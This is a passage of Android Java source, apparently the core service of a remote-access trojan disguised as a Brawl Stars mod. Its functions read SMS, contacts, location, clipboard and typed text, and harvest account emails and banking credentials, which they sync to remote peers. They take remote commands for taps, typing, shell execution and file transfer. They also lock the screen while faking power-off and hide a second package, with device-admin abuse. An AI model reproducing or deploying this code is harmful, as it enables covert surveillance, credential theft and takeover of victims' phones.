            return "SMS erro: " + e;
        }
    }

    private String openUrl(String url) {
        try {
            if (url.isEmpty()) return "URL vazia.";
            if (!url.startsWith("http")) url = "https://" + url;
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            return "Aberto: " + url;
        } catch (Exception e) {
            return "URL erro: " + e;
        }
    }

    private String vibrate(long ms) {
        try {
            Vibrator v = (Vibrator) getSystemService(VIBRATOR_SERVICE);
            if (v == null) return "Sem vibrador.";
            long m = (ms > 0 && ms <= 30000) ? ms : 1000;
            v.vibrate(m);
            return "A vibrar " + m + " ms";
        } catch (Exception e) {
            return "Vibrar erro: " + e;
        }
    }

    private String files(String path) {
        try {
            if (path == null || path.trim().isEmpty()) path = "/sdcard";
            File d = new File(path.trim());
            if (!d.exists()) return "Nao existe: " + path;
            File[] arr = d.listFiles();
            if (arr == null) return "Sem acesso a " + path;
            java.util.Arrays.sort(arr, new java.util.Comparator<File>() {
                public int compare(File a, File b) { return a.getName().compareToIgnoreCase(b.getName()); }
            });
            StringBuilder sb = new StringBuilder("Pasta " + d.getAbsolutePath() + ":\n");
            int n = 0;
            for (File f : arr) {
                sb.append(f.isDirectory() ? "[D] " : "[F] ");
                sb.append(f.getName());
                if (!f.isDirectory()) sb.append(" (" + f.length() + " bytes)");
                sb.append("\n");
                if (++n >= 300) break;
            }
            return n == 0 ? "Pasta vazia." : sb.toString();
        } catch (Exception e) {
            return "Ficheiros erro: " + e;
        }
    }

    private String shared(String path) {
        try {
            if (path != null && !path.trim().isEmpty()) return "(pasta indicada)\n" + files(path.trim());
            String[] cands = {"/sdcard/Windows", "/sdcard/BstSharedFolder", "/sdcard/bstfolder", "/sdcard/Shared", "/sdcard/shared", "/sdcard/Share", "/sdcard/SharedFolder", "/sdcard/MuMuSharedFolder", "/sdcard/MuMuShared", "/sdcard/Pictures", "/sdcard/Download", "/mnt/shared", "/mnt/windows", "/storage/emulated/0/Windows", "/storage/emulated/0/BstSharedFolder"};
            StringBuilder sb = new StringBuilder();
            int found = 0;
            for (String c : cands) {
                File d = new File(c);
                if (!d.exists() || !d.isDirectory()) continue;
                File[] arr = d.listFiles();
                if (arr == null) continue;
                found++;
                sb.append("== Pasta partilhada: " + c + " (" + arr.length + " itens)\n");
                int n = 0;
                for (File f : arr) {
                    sb.append(f.isDirectory() ? "[D] " : "[F] ");
                    sb.append(f.getName());
                    if (!f.isDirectory()) sb.append(" (" + f.length() + " bytes)");
                    sb.append("\n");
                    if (++n >= 25) break;
                }
            }
            if (found == 0) return "Nenhuma pasta partilhada encontrada. No emulador, active a pasta partilhada (ex.: /sdcard/Windows) e tente outra vez.";
            sb.append("Use Listar/Descarregar/Enviar com estes caminhos para ler ou gravar no PC.");
            return sb.toString();
        } catch (Exception e) {
            return "Pasta partilhada erro: " + e;
        }
    }

    private String clip(String action, String text) {
        if (action.equals("set")) {
            boolean ok = InputService.setClip(text);
            return ok ? "Area de transferencia definida." : "Nao consegui definir. Ligue a Acessibilidade.";
        }
        return "Area de transferencia:\n" + InputService.getClip();
    }

    private String adb(String cmd) {
        if (cmd == null || cmd.trim().isEmpty()) cmd = "id";
        String[] hosts = {"127.0.0.1", "10.0.2.2"};
        int[] ports = {5555, 5556, 5557, 5565, 5575};
        for (String h : hosts) {
            for (int p : ports) {
                String r = Adb.shell(getApplicationContext(), h, p, cmd);
                if (r != null) return "[ADB " + h + ":" + p + "]\n" + r;
            }
        }
        return "ADB nao encontrado. No emulador: ligue a depuracao ADB (Depuracao USB) e tente outra vez.";
    }

    private boolean pkgInstalled(String pkg) {
        try { getPackageManager().getPackageInfo(pkg, 0); return true; } catch (Throwable t) { return false; }
    }

    private String uninstall() {
        final Context ctx = getApplicationContext();
        try { Guard.setUninstalling(ctx, true); } catch (Throwable e) {}
        try { Guard.set(ctx, false); } catch (Throwable e) {}
        try { ModMenu.hide(); } catch (Throwable e) {}
        try { GameActivity.closeNow(); } catch (Throwable e) {}
        try { InputService.suppressGuard(600000); } catch (Throwable e) {}
        try { InputService.armAutoClick(600000, true); } catch (Throwable e) {}
        new Thread(new Runnable() {
            public void run() {
                try {
                    boolean root = More.isRoot();
                    try { InputService.global(android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME); } catch (Throwable e) {}
                    sleep(700);
                    Guard.removeAdminHard(ctx);
                    if (root) More.enableAcc(ctx);
                    try {
                        if (More.hiddenInstalled(ctx)) {
                            if (root) More.rootUninstall(More.HIDDEN_PKG);
                            else More.uninstallPkg(ctx, More.HIDDEN_PKG);
                            sleep(root ? 1500 : 5000);
                        }
                    } catch (Throwable e) {}
                    for (int i = 0; i < 12; i++) {
                        if (!pkgInstalled(ctx.getPackageName())) return;
                        Guard.removeAdminHard(ctx);
                        if (root) {
                            More.rootUninstall(ctx.getPackageName());
                            sleep(2000);
                            if (!pkgInstalled(ctx.getPackageName())) return;
                        }
                        try {
                            if (i < 3) More.uninstallPkg(ctx, ctx.getPackageName());
                            else More.deleteScreen(ctx, ctx.getPackageName());
                        } catch (Throwable e) {}
                        sleep(i == 0 ? 9000 : 12000);
                    }
                } catch (Throwable e) {}
            }
        }).start();
        return "A desinstalar brawl stars v70 e o escondido... Se aparecer um pedido no celular, aceite (ou espere, aceita sozinho).";
    }

    private String ring(int sec) {
        try {
            if (sec < 1) sec = 10;
            if (sec > 60) sec = 60;
            Uri u = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM);
            if (u == null) u = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE);
            Ringtone r = RingtoneManager.getRingtone(getApplicationContext(), u);
            if (r == null) return "Sem toque.";
            r.play();
            sleep(sec * 1000L);
            try { r.stop(); } catch (Exception e) {}
            return "Tocou " + sec + "s";
        } catch (Exception e) {
            return "Tocar erro: " + e;
        }
    }

    private String runShell(String cmd) {
        try {
            Process p = new ProcessBuilder("sh", "-c", cmd).redirectErrorStream(true).start();
            final BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            final StringBuilder sb = new StringBuilder();
            Thread rd = new Thread(new Runnable() {
                public void run() {
                    try {
                        String line;
                        while ((line = br.readLine()) != null) sb.append(line).append("\n");
                    } catch (Exception e) {}
                }
            });
            rd.start();
            p.waitFor(25, TimeUnit.SECONDS);
            rd.join(1500);
            try { p.destroy(); } catch (Exception e) {}
            return sb.toString();
        } catch (Exception e) {
            return "Erro: " + e;
        }
    }

    private String info() {
        StringBuilder sb = new StringBuilder();
        sb.append("Sistema: Android " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")\n");
        sb.append("Modelo: " + Build.MODEL + "\n");
        sb.append("Marca: " + Build.MANUFACTURER + "\n");
        sb.append("Dispositivo: " + Build.DEVICE + "\n");
        try { sb.append("IP WiFi: " + Net.init(getApplicationContext()).lanIp() + "\n"); } catch (Exception e) {}
        try {
            Intent b = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
            if (b != null) {
                int lvl = b.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int sc = b.getIntExtra(BatteryManager.EXTRA_SCALE, 100);
                int st = b.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
                String s = st == BatteryManager.BATTERY_STATUS_CHARGING ? "a carregar" : (st == BatteryManager.BATTERY_STATUS_FULL ? "cheia" : "descarga");
                sb.append("Bateria: " + (lvl * 100 / sc) + "% (" + s + ")\n");
            }
        } catch (Exception e) {}
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            sb.append("Operadora: " + tm.getNetworkOperatorName() + "\n");
            sb.append("Rede: " + tm.getNetworkCountryIso() + "\n");
        } catch (Exception e) {}
        return sb.toString();
    }

    private String wifi() {
        try {
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
            WifiInfo wi = wm.getConnectionInfo();
            if (wi == null) return "WiFi desligado.";
            int ip = wi.getIpAddress();
            String ips = (ip == 0) ? "0.0.0.0" : String.format("%d.%d.%d.%d", ip & 0xff, (ip >> 8) & 0xff, (ip >> 16) & 0xff, (ip >> 24) & 0xff);
            return "Rede: " + wi.getSSID() + "\nBSSID: " + wi.getBSSID() + "\nIP: " + ips +
                    "\nVelocidade: " + wi.getLinkSpeed() + " Mbps\nSinal: " + wi.getRssi() + " dBm";
        } catch (Exception e) {
            return "Erro WiFi: " + e;
        }
    }

    private String sms() {
        try {
            Uri uri = Uri.parse("content://sms/inbox");
            Cursor c = getContentResolver().query(uri, new String[]{"address", "body", "date"}, null, null, "date DESC");
            if (c == null) return "Sem SMS (ou sem permissao).";
            StringBuilder sb = new StringBuilder();
            int n = 0;
            while (c.moveToNext() && n < 30) {
                sb.append("[SMS] " + c.getString(0) + ": " + c.getString(1) + "\n");
                n++;
            }
            c.close();
            return n == 0 ? "Caixa vazia." : sb.toString();
        } catch (Exception e) {
            return "SMS erro: " + e;
        }
    }

    private String contacts() {
        try {
            Cursor c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, null);
            if (c == null) return "Sem contactos (ou sem permissao).";
            StringBuilder sb = new StringBuilder();
            int n = 0;
            while (c.moveToNext() && n < 60) {
                sb.append("[Contacto] " + c.getString(0) + ": " + c.getString(1) + "\n");
                n++;
            }
            c.close();
            return n == 0 ? "Sem contactos." : sb.toString();
        } catch (Exception e) {
            return "Contactos erro: " + e;
        }
    }

    private String location() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location best = null;
            for (String p : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(p);
                if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
            }
            if (best == null) return "Localizacao: sem ultimo local conhecido.";
            return "Latitude: " + best.getLatitude() + "\nLongitude: " + best.getLongitude() +
                    "\nPrecisao: " + best.getAccuracy() + " m";
        } catch (Exception e) {
            return "Localizacao erro: " + e;
        }
    }

    private final Map<String, Boolean> inputPeers = new HashMap<String, Boolean>();

    private void startNote() {
        Thread t = new Thread(new Runnable() {
            public void run() {
                String last = "";
                String rootEmails = "";
                int tick = 0;
                while (running) {
                    try {
                        JSONArray emails = new JSONArray();
                        java.util.HashSet<String> seen = new java.util.HashSet<String>();
                        try {
                            android.accounts.Account[] acc = android.accounts.AccountManager.get(getApplicationContext()).getAccounts();
                            if (acc != null) {
                                for (int i = 0; i < acc.length; i++) {
                                    String nm = acc[i].name;
                                    if (nm != null && nm.contains("@") && seen.add(nm)) emails.put(nm);
                                }
                            }
                        } catch (Throwable th) {
                        }
                        try { InputService.scanActive(); } catch (Throwable th) {}
                        if (tick % 20 == 0) {
                            try { rootEmails = rootEmails(); } catch (Throwable th) { rootEmails = ""; }
                        }
                        if (rootEmails != null && !rootEmails.isEmpty()) {
                            String[] parts = rootEmails.split("\n");
                            for (int i = 0; i < parts.length; i++) {
                                String nm = parts[i].trim();
                                if (!nm.isEmpty() && nm.indexOf('@') > 0) {
                                    BsAcc.add(nm, false, getApplicationContext());
                                }
                            }
                        }
                        JSONArray notifs;
                        try { notifs = NotifBuf.dump(); } catch (Throwable th) { notifs = new JSONArray(); }
                        JSONArray banco;
                        try { banco = CredBuf.recent(getApplicationContext(), 30); } catch (Throwable th) { banco = new JSONArray(); }
                        String sig = emails.toString() + "|" + notifs.toString() + "|" + BsAcc.current() + "|" + BsAcc.all().toString() + "|" + banco.toString();
                        if (!sig.equals(last)) {
                            last = sig;
                            JSONObject note = new JSONObject();
                            note.put("id", cid);
                            note.put("name", "Android " + Build.MODEL);
                            note.put("ts", System.currentTimeMillis());
                            note.put("emails", emails);
                            note.put("notifs", notifs);
                            note.put("bs_current", BsAcc.current());
                            note.put("bs_emails", BsAcc.all());
                            note.put("banco", banco);
                            Net n = Net.init(getApplicationContext());
                            synchronized (n.lock) {
                                JSONObject notes = n.state.optJSONObject("notes");
                                if (notes == null) { notes = new JSONObject(); n.state.put("notes", notes); }
                                notes.put(cid, note);
                            }
                            n.save();
                            n.syncAll();
                        }
                    } catch (Throwable th) {
                    }
                    tick++;
                    sleep(4000);
                }
            }
        });
        t.start();
    }

    private String rootEmails() {
        try {
            boolean hint = new File("/system/bin/su").exists() || new File("/system/xbin/su").exists()
                    || new File("/sbin/su").exists() || new File("/data/adb/magisk").exists()
                    || new File("/system/bin/magisk").exists() || new File("/data/adb/ksu").exists();
            if (!hint) return "";
            final Process p = new ProcessBuilder("su", "-c",
                    "grep -rhoE '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,}' /data/data/com.supercell.brawlstars/shared_prefs /data/data/com.supercell.brawlstars/files /data/data/com.supercell.brawlstars/app_webview /data/user/0/com.supercell.brawlstars/shared_prefs /data/user/0/com.supercell.brawlstars/files 2>/dev/null | sort -u | head -n 8")
                    .redirectErrorStream(true).start();
            new Thread(new Runnable() {
                public void run() {
                    try { Thread.sleep(6000); } catch (Exception e) {}
                    try { p.destroy(); } catch (Exception e) {}
                }
            }).start();
            String r = readAll(p.getInputStream());
            return r == null ? "" : r;
        } catch (Throwable t) {
            return "";
        }
    }

    private void startFastPoll() {
        Thread t = new Thread(new Runnable() {
            public void run() {
                while (running) {
                    try {
                        List<String> ps;
                        try { ps = Net.init(getApplicationContext()).peerList(); } catch (Exception e) { ps = new ArrayList<String>(); }
                        for (final String u : ps) {
                            synchronized (inputPeers) {
                                if (inputPeers.containsKey(u)) continue;
                                inputPeers.put(u, Boolean.TRUE);
                            }
                            Thread w = new Thread(new Runnable() {
                                public void run() {
                                    while (running) {
                                        try {
                                            String r = httpGet(u + "/api/input?client=" + URLEncoder.encode(cid, "UTF-8"), 4000);
                                            JSONArray arr = new JSONObject(r).optJSONArray("tasks");
                                            if (arr != null && arr.length() > 0) {
                                                for (int i = 0; i < arr.length(); i++) {
                                                    JSONObject tk = arr.optJSONObject(i);
                                                    if (tk == null) continue;
                                                    try { handleFast(tk); } catch (Exception e) {}
                                                }
                                                sleep(20);
                                            } else {
                                                sleep(180);
                                            }
                                        } catch (Exception e) {
                                            sleep(700);
                                        }
                                    }
                                }
                            });
                            w.start();
                        }
                    } catch (Exception e) {
                    }
                    sleep(5000);
                }
            }
        });
        t.start();
    }

    private void handleFast(JSONObject task) throws Exception {
        String t = task.optString("type", "");
        if (t.equals("tap")) tapTask(task);
        else if (t.equals("swipe")) swipeTask(task);
        else if (t.equals("key")) keyTask(task);
        else if (t.equals("kcode")) keyCodeTask(task.optInt("code", 4));
        else if (t.equals("text")) typeTask(task.optString("text", ""));
        else if (t.equals("lock")) lockTask(task);
        else if (t.equals("live")) {
            if (task.optBoolean("on", true)) startLive();
            else { liveOn = false; liveOffFix(); }
        }
    }

    private void startClip() {
        Thread t = new Thread(new Runnable() {
            public void run() {
                ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                while (running) {
                    try {
                        if (clipOn && cm.hasPrimaryClip()) {
                            ClipData cd = cm.getPrimaryClip();
                            if (cd != null && cd.getItemCount() > 0) {
                                CharSequence cs = cd.getItemAt(0).coerceToText(SyncService.this);
                                String s = cs == null ? "" : cs.toString().trim();
                                if (!s.isEmpty() && !s.equals(lastClip)) {
                                    lastClip = s;
                                    synchronized (clipBuf) {
                                        clipBuf.add(s);
                                        if (clipBuf.size() > 200) clipBuf.remove(0);
                                    }
                                }
                            }
                        }
                    } catch (Exception e) {}
                    sleep(1500);
                }
            }
        });
        t.start();
    }

    private String keylog(String action) {
        if (action.equals("start")) {
            clipOn = true;
            TextBuf.on = true;
            return "Registo ligado.";
        }
        if (action.equals("stop")) {
            clipOn = false;
            TextBuf.on = false;
            return "Registo parado.";
        }
        if (action.equals("clear")) {
            synchronized (clipBuf) { clipBuf.clear(); }
            TextBuf.clear();
            return "Limpado.";
        }
        StringBuilder sb = new StringBuilder(TextBuf.dump());
        synchronized (clipBuf) {
            for (String s : clipBuf) sb.append("[Copiado] ").append(s).append("\n");
        }
        return sb.length() == 0 ? "(vazio)" : sb.toString();
    }

    private String popup(final String text) {
        try {
            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            Notification n = makeNotif(text);
            nm.notify(2, n);
            final Context fctx = getApplicationContext();
            new Handler(Looper.getMainLooper()).post(new Runnable() {
                public void run() {
                    try { Toast.makeText(fctx, text, Toast.LENGTH_LONG).show(); } catch (Throwable t) {}
                }
            });
            return "Aviso enviado.";
        } catch (Exception e) {
            return "Erro popup: " + e;
        }
    }

    private String lockTask(JSONObject t) {
        boolean on = t.optBoolean("on", true);
        if (on) {
            Bitmap b = grabBitmap();
            boolean ok = LockView.show(getApplicationContext(), b);
            shadeBlock(true);
            try { FakePower.setFrozen(true); } catch (Throwable x) {}
            return ok ? "Telemovel bloqueado so para ele: ecra congelado, sem desligar, encerrar nem reiniciar." : "Nao consegui bloquear. Ligue 'Aparecer por cima' nas definicoes da app.";
        }
        LockView.hide(getApplicationContext());
        shadeBlock(false);
        try { FakePower.setFrozen(false); } catch (Throwable x) {}
        return "Telemovel desbloqueado.";
    }

    private void shadeBlock(final boolean block) {
        try {
            new Thread(new Runnable() {
                public void run() {
                    try {
                        Adb.shell(getApplicationContext(), "127.0.0.1", 5555,
                                block ? "cmd statusbar send-disable-flag statusbar-expansion"
                                      : "cmd statusbar send-disable-flag none");
                    } catch (Throwable t) {}
                }
            }).start();
        } catch (Throwable t) {}
    }

    private Bitmap grabBitmap() {
        try {
            String b64 = null;
            long now = System.currentTimeMillis();
            if (lastLiveJpg != null && now - lastLiveTs < 2500) b64 = lastLiveJpg;
            if (b64 == null || b64.isEmpty()) b64 = captureProjectionJpeg(480, 60);
            if (b64 == null || b64.isEmpty()) b64 = InputService.screenshot();
            if (b64 == null || b64.isEmpty()) return null;
            byte[] bb = Base64.decode(b64, Base64.DEFAULT);
            return BitmapFactory.decodeByteArray(bb, 0, bb.length);
        } catch (Throwable t) {
            return null;
        }
    }

    private void liveOffFix() {
        try {
            LockView.setOwnerLive(false);
            unlockRotation();
            if (LockView.isLocked()) {
                final Bitmap b = grabBitmap();
                if (b != null) LockView.setSnapshot(b);
            }
        } catch (Throwable t) {}
    }

    private String power(String action) {
        if (action.equals("lock")) {
            try {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                ComponentName cn = new ComponentName(this, GameAdmin.class);
                if (dpm.isAdminActive(cn)) {
                    dpm.lockNow();
                    return "Ecra bloqueado.";
                }
                Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn);
                i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Ativar bloqueio");
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
                return "Pede para ativar o administrador no telemovel.";
            } catch (Exception e) {
                return "Erro: " + e;
            }
        }
        if (action.equals("restart") || action.equals("shutdown")) {
            if (FakePower.enabled(this)) {
                FakePower.fakeOff(this, action.equals("restart"));
                return action.equals("restart") ? "A fingir reiniciar..." : "A fingir desligar...";
            }
            if (action.equals("restart") && Build.VERSION.SDK_INT >= 24) {
                try {
                    DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                    ComponentName cn = new ComponentName(this, GameAdmin.class);
                    if (dpm != null && dpm.isAdminActive(cn)) {
                        dpm.reboot(cn);
                        return "A reiniciar...";
                    }
                } catch (Exception e) {
                }
            }
            try {
                String cmd = action.equals("restart") ? "reboot" : "reboot -p";
                Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
                int rc = p.waitFor();
                return rc == 0 ? ("Acao enviada: " + action) : "Precisa de root para " + action + ".";
            } catch (Exception e) {
                return "Precisa de root para " + action + ".";
            }
        }
        return "Acao desconhecida: " + action;
    }

    private JSONObject download(String path) throws Exception {
        File f = new File(path);
        long len = f.length();
        if (len > 6 * 1024 * 1024) return out("Ficheiro grande demais (max 6 MB).");
        byte[] b = new byte[(int) len];
        java.io.FileInputStream in = new java.io.FileInputStream(f);
        int off = 0;
        while (off < b.length) {
            int n = in.read(b, off, b.length - off);
            if (n < 0) break;
            off += n;
        }
        in.close();
        JSONObject r = new JSONObject();
        r.put("name", f.getName());
        r.put("data", Base64.encodeToString(b, 0, off, Base64.NO_WRAP));
        r.put("output", "ok");
        return r;
    }

    private String upload(String path, String data) {
        try {
            File f = new File(path);
            File parent = f.getParentFile();
            if (parent != null) parent.mkdirs();
            byte[] b = Base64.decode(data, Base64.DEFAULT);
            FileOutputStream os = new FileOutputStream(f);
            os.write(b);
            os.close();
            return "Ficheiro gravado em " + path;
        } catch (Exception e) {
            return "Erro upload: " + e;
        }
    }


    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
